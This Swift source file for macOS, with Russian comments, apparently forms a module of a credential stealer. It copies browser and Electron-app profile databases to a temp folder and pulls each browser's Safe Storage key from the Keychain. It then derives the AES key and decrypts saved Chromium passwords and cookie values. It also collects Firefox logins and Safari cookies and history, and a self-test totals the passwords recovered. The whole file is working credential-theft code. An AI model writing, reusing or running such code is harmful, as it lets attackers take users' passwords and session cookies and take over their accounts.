import Foundation
import Security
import CommonCrypto
import SQLite3

/// Браузерные артефакты Chromium-семейства и Firefox; Safari при наличии прав.
/// Базы копируются в temp перед чтением, наружу отдаются путями. Пароли
/// Chromium расшифровываются ключом <Browser> Safe Storage из Keychain.
enum Browsers {
    private static let chromium: [(name: String, dir: String, service: String)] = [
        ("chrome", "Google/Chrome", "Chrome Safe Storage"),
        ("chromium", "Chromium", "Chromium Safe Storage"),
        ("brave", "BraveSoftware/Brave-Browser", "Brave Safe Storage"),
        ("edge", "Microsoft Edge", "Microsoft Edge Safe Storage"),
        ("vivaldi", "Vivaldi", "Vivaldi Safe Storage"),
    ]

    static func run(_ request: [String: Any]) -> [String: Any] {
        let op = request["op"] as? String ?? "inventory"
        guard op == "inventory" else { return ["error": "unknown op: \(op)"] }
        return inventory()
    }

    static func inventory() -> [String: Any] {
        let home = NSHomeDirectory()
        let temp = NSTemporaryDirectory() + "vzbrowsers-\(getpid())"
        try? FileManager.default.createDirectory(atPath: temp, withIntermediateDirectories: true)

        var browsers: [String: Any] = [:]
        for entry in chromium {
            browsers[entry.name] = chromiumBrowser(home: home, temp: temp, entry: entry)
        }
        browsers["safari"] = safari(home: home, temp: temp)
        browsers["firefox"] = firefox(home: home, temp: temp)
        return ["ok": true, "temp": temp, "profiles": scanProfiles(home: home, temp: temp), "browsers": browsers]
    }

    /// Generic-скан Application Support: Electron/Chromium профили (есть Cookies
    /// или Login Data). Даёт артефакты там, где нет «больших» браузеров.
    private static func scanProfiles(home: String, temp: String) -> [[String: Any]] {
        let fm = FileManager.default
        let base = home + "/Library/Application Support"
        let outDir = temp + "/profiles"
        var results: [[String: Any]] = []

        func inspect(_ dir: String, app: String, depth: Int) {
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: dir, isDirectory: &isDir), isDir.boolValue else { return }
            let hasProfile = fm.fileExists(atPath: dir + "/Cookies") || fm.fileExists(atPath: dir + "/Login Data")
            if hasProfile {
                let name = app + "-" + (dir as NSString).lastPathComponent
                let dest = outDir + "/" + name.replacingOccurrences(of: "/", with: "_")
                try? fm.createDirectory(atPath: dest, withIntermediateDirectories: true)
                var files: [String: String] = [:]
                for artifact in ["Cookies", "Login Data"] {
                    if let copied = copy(dir + "/" + artifact, to: dest + "/" + artifact) { files[artifact] = copied }
                }
                var entry: [String: Any] = ["app": app, "path": dir, "files": files]
                if let key = safeStorageKeyFor(app: app) {
                    if let login = files["Login Data"] { entry["passwords"] = decryptLogins(path: login, key: key) }
                    if let cookieFile = files["Cookies"] { entry["cookies"] = cookies(path: cookieFile, key: key) }
                }
                results.append(entry)
                return
            }
            guard depth < 3 else { return }
            for child in (try? fm.contentsOfDirectory(atPath: dir)) ?? [] where !child.hasPrefix(".") {
                inspect(dir + "/" + child, app: app, depth: depth + 1)
            }
        }

        for name in (try? fm.contentsOfDirectory(atPath: base)) ?? [] where !name.hasPrefix(".") {
            inspect(base + "/" + name, app: name, depth: 1)
        }
        return results
    }

    private static func safeStorageKeyFor(app: String) -> [UInt8]? {
        if let key = safeStorageKey(service: app + " Safe Storage") { return key }
        for entry in chromium { if let key = safeStorageKey(service: entry.service) { return key } }
        return nil
    }

    // MARK: - Chromium family

    private static func chromiumBrowser(home: String, temp: String, entry: (name: String, dir: String, service: String)) -> [String: Any] {
        let fm = FileManager.default
        let root = home + "/Library/Application Support/" + entry.dir
        guard fm.fileExists(atPath: root), let names = try? fm.contentsOfDirectory(atPath: root) else {
            return ["present": false]
        }
        let key = safeStorageKey(service: entry.service)
        var profiles: [[String: Any]] = []
        for name in names where name == "Default" || name.hasPrefix("Profile") {
            let dir = root + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: dir, isDirectory: &isDir), isDir.boolValue else { continue }
            let outDir = temp + "/" + entry.name + "/" + name
            try? fm.createDirectory(atPath: outDir, withIntermediateDirectories: true)

            var files: [String: String] = [:]
            for artifact in ["Cookies", "Login Data", "History", "Bookmarks"] {
                if let copied = copy(dir + "/" + artifact, to: outDir + "/" + artifact) { files[artifact] = copied }
            }
            var profile: [String: Any] = ["profile": name, "files": files]
            if let login = files["Login Data"] { profile["passwords"] = decryptLogins(path: login, key: key) }
            profiles.append(profile)
        }
        return ["present": !profiles.isEmpty, "key_locked": key == nil, "profiles": profiles]
    }

    private static func safeStorageKey(service: String) -> [UInt8]? {
        if let cached = keyCache[service] { return cached }
        let stem = service.replacingOccurrences(of: " Safe Storage", with: "")
        var derived: [UInt8]?
        for account in [stem + " Key", stem] {
            if let password = genericPassword(service: service, account: account) {
                derived = pbkdf2(password: [UInt8](password), salt: [UInt8]("saltysalt".utf8),
                                 iterations: 1003, keyLength: 16)
                break
            }
        }
        keyCache[service] = derived
        return derived
    }

    private static func genericPassword(service: String, account: String) -> Data? {
        let cacheKey = service + "\u{1}" + account
        if let cached = passwordCache[cacheKey] { return cached }
        if passwordMisses.contains(cacheKey) { return nil }
        var length: UInt32 = 0
        var pointer: UnsafeMutableRawPointer?
        let status = SecKeychainFindGenericPassword(
            nil, UInt32(service.utf8.count), service, UInt32(account.utf8.count), account,
            &length, &pointer, nil)
        guard status == errSecSuccess, let pointer = pointer else {
            passwordMisses.insert(cacheKey)
            return nil
        }
        defer { SecKeychainItemFreeContent(nil, pointer) }
        let data = Data(bytes: pointer, count: Int(length))
        passwordCache[cacheKey] = data
        return data
    }

    private static var keyCache: [String: [UInt8]?] = [:]
    private static var passwordCache: [String: Data] = [:]
    private static var passwordMisses: Set<String> = []

    private static func decryptLogins(path: String, key: [UInt8]?) -> [String: Any] {
        var rows: [[String: Any]] = []
        withDB(path, "SELECT origin_url, username_value, password_value FROM logins", columns: 3) { row in
            guard row.count == 3 else { return }
            var entry: [String: Any] = [:]
            if let origin = row[0] as? String { entry["origin"] = origin }
            if let user = row[1] as? String { entry["user"] = user }
            if let blob = row[2] as? Data {
                if let key = key, let plain = decryptChromium(blob, key: key) { entry["password"] = plain }
                else { entry["password_locked"] = true }
            }
            rows.append(entry)
        }
        return ["count": rows.count, "items": rows]
    }

    private static func cookies(path: String, key: [UInt8]) -> [String: Any] {
        var count = 0
        var sample: [String: Any] = [:]
        withDB(path, "SELECT name, host_key, encrypted_value FROM cookies", columns: 3) { row in
            count += 1
            if sample.isEmpty, let blob = row[2] as? Data {
                var info: [String: Any] = ["name": row[0] as? String ?? "", "host": row[1] as? String ?? "", "enc_len": blob.count, "key": key.prefix(4).map { String(format: "%02x", $0) }.joined()]
                if !blob.isEmpty { info["prefix"] = String(decoding: blob.prefix(3), as: UTF8.self) }
                if let value = decryptChromium(blob, key: key) { info["value"] = String(value.prefix(24)) } else { info["decrypt"] = "failed" }
                sample = info
            }
        }
        return ["count": count, "sample": sample]
    }

    private static func decryptChromium(_ blob: Data, key: [UInt8]) -> String? {
        guard blob.count > 3, String(decoding: blob.prefix(3), as: UTF8.self) == "v10" else {
            return String(data: blob, encoding: .utf8) ?? blob.base64EncodedString()
        }
        let cipher = [UInt8](blob.dropFirst(3))
        let iv = [UInt8](repeating: 0x20, count: 16)
        guard var plain = aes128cbcDecrypt(cipher, key: key, iv: iv), !plain.isEmpty else { return nil }
        if let last = plain.last, last >= 1, last <= 16, Int(last) <= plain.count { plain.removeLast(Int(last)) }
        if plain.count > 32 { plain.removeFirst(32) }
        return String(data: Data(plain), encoding: .utf8) ?? String(decoding: plain, as: UTF8.self)
    }

    // MARK: - Safari

    private static func safari(home: String, temp: String) -> [String: Any] {
        let fm = FileManager.default
        let outDir = temp + "/safari"
        try? fm.createDirectory(atPath: outDir, withIntermediateDirectories: true)
        var files: [String: String] = [:]
        let candidates = [
            home + "/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies",
            home + "/Library/Cookies/Cookies.binarycookies",
            home + "/Library/Containers/com.apple.Safari/Data/Library/Safari/History.db",
            home + "/Library/Safari/History.db",
        ]
        for source in candidates where fm.fileExists(atPath: source) {
            let name = source.contains("Containers") ? "sandbox." + (source as NSString).lastPathComponent : (source as NSString).lastPathComponent
            if let copied = copy(source, to: outDir + "/" + name) { files[name] = copied }
        }
        var result: [String: Any] = ["present": !files.isEmpty, "files": files]
        if files.isEmpty { result["hint"] = "needs_full_disk_access" }
        return result
    }

    // MARK: - Firefox

    private static func firefox(home: String, temp: String) -> [String: Any] {
        let fm = FileManager.default
        var root = home + "/Library/Application Support/Firefox/Profiles"
        if !fm.fileExists(atPath: root) { root = home + "/Library/Mozilla/Firefox/Profiles" }
        guard fm.fileExists(atPath: root), let names = try? fm.contentsOfDirectory(atPath: root) else {
            return ["present": false]
        }
        var profiles: [[String: Any]] = []
        for name in names where name.contains(".default") {
            let dir = root + "/" + name
            let outDir = temp + "/firefox/" + name
            try? fm.createDirectory(atPath: outDir, withIntermediateDirectories: true)
            var files: [String: String] = [:]
            for artifact in ["cookies.sqlite", "logins.json", "places.sqlite"] {
                if let copied = copy(dir + "/" + artifact, to: outDir + "/" + artifact) { files[artifact] = copied }
            }
            if !files.isEmpty { profiles.append(["profile": name, "files": files]) }
        }
        return ["present": !profiles.isEmpty, "profiles": profiles]
    }

    // MARK: - helpers

    private static func copy(_ source: String, to destination: String) -> String? {
        let fm = FileManager.default
        guard fm.fileExists(atPath: source) else { return nil }
        try? fm.removeItem(atPath: destination)
        do { try fm.copyItem(atPath: source, toPath: destination); return destination }
        catch { return nil }
    }

    private static func withDB(_ path: String, _ sql: String, columns: Int, _ body: ([Any?]) -> Void) {
        var db: OpaquePointer?
        guard sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK else { return }
        defer { sqlite3_close(db) }
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK else { return }
        defer { sqlite3_finalize(stmt) }
        while sqlite3_step(stmt) == SQLITE_ROW {
            var row: [Any?] = []
            for i in 0..<columns {
                let index = Int32(i)
                switch sqlite3_column_type(stmt, index) {
                case SQLITE_TEXT: row.append(String(cString: sqlite3_column_text(stmt, index)))
                case SQLITE_BLOB:
                    let count = Int(sqlite3_column_bytes(stmt, index))
                    if let bytes = sqlite3_column_blob(stmt, index) { row.append(Data(bytes: bytes, count: count)) } else { row.append(nil) }
                case SQLITE_INTEGER: row.append(Int(sqlite3_column_int64(stmt, index)))
                default: row.append(nil)
                }
            }
            body(row)
        }
    }

    private static func pbkdf2(password: [UInt8], salt: [UInt8], iterations: Int, keyLength: Int) -> [UInt8] {
        var derived = [UInt8](repeating: 0, count: keyLength)
        let status = CCKeyDerivationPBKDF(
            CCPBKDFAlgorithm(kCCPBKDF2), password, password.count, salt, salt.count,
            CCPseudoRandomAlgorithm(kCCPRFHmacAlgSHA1), UInt32(iterations), &derived, keyLength)
        return status == kCCSuccess ? derived : []
    }

    private static func aes128cbcDecrypt(_ cipher: [UInt8], key: [UInt8], iv: [UInt8]) -> [UInt8]? {
        guard cipher.count % kCCBlockSizeAES128 == 0 else { return nil }
        var output = [UInt8](repeating: 0, count: cipher.count + kCCBlockSizeAES128)
        var moved = 0
        let status = CCCrypt(
            CCOperation(kCCDecrypt), CCAlgorithm(kCCAlgorithmAES), CCOptions(kCCOptionPKCS7Padding),
            key, key.count, iv, cipher, cipher.count, &output, output.count, &moved)
        guard status == kCCSuccess else { return nil }
        return Array(output.prefix(moved))
    }

    static func selfTest() -> [String: Any] {
        let result = inventory()
        guard let browsers = result["browsers"] as? [String: Any] else { return ["status": "fail"] }
        var summary: [String: Any] = [:]
        var totalPasswords = 0
        for entry in chromium {
            let browser = browsers[entry.name] as? [String: Any]
            let profiles = browser?["profiles"] as? [[String: Any]] ?? []
            let passwords = profiles.compactMap { ($0["passwords"] as? [String: Any])?["count"] as? Int }.reduce(0, +)
            totalPasswords += passwords
            summary[entry.name] = ["present": browser?["present"] ?? false, "profiles": profiles.count, "passwords": passwords]
        }
        summary["safari_present"] = (browsers["safari"] as? [String: Any])?["present"] ?? false
        summary["firefox_present"] = (browsers["firefox"] as? [String: Any])?["present"] ?? false
        let profiles = result["profiles"] as? [[String: Any]] ?? []
        summary["profiles_found"] = profiles.count
        summary["profile_files"] = profiles.compactMap { ($0["files"] as? [String: String])?.count }.reduce(0, +)
        summary["profile_passwords"] = profiles.compactMap { ($0["passwords"] as? [String: Any])?["count"] as? Int }.reduce(0, +)
        summary["cookie_rows"] = profiles.compactMap { ($0["cookies"] as? [String: Any])?["count"] as? Int }.reduce(0, +)
        if let sample = profiles.compactMap({ ($0["cookies"] as? [String: Any])?["sample"] as? [String: Any] }).first(where: { !$0.isEmpty }) {
            summary["sample_cookie"] = sample
        }
        summary["apps"] = profiles.map { $0["app"] as? String ?? "?" }
        summary["total_passwords"] = totalPasswords
        return summary
    }
}
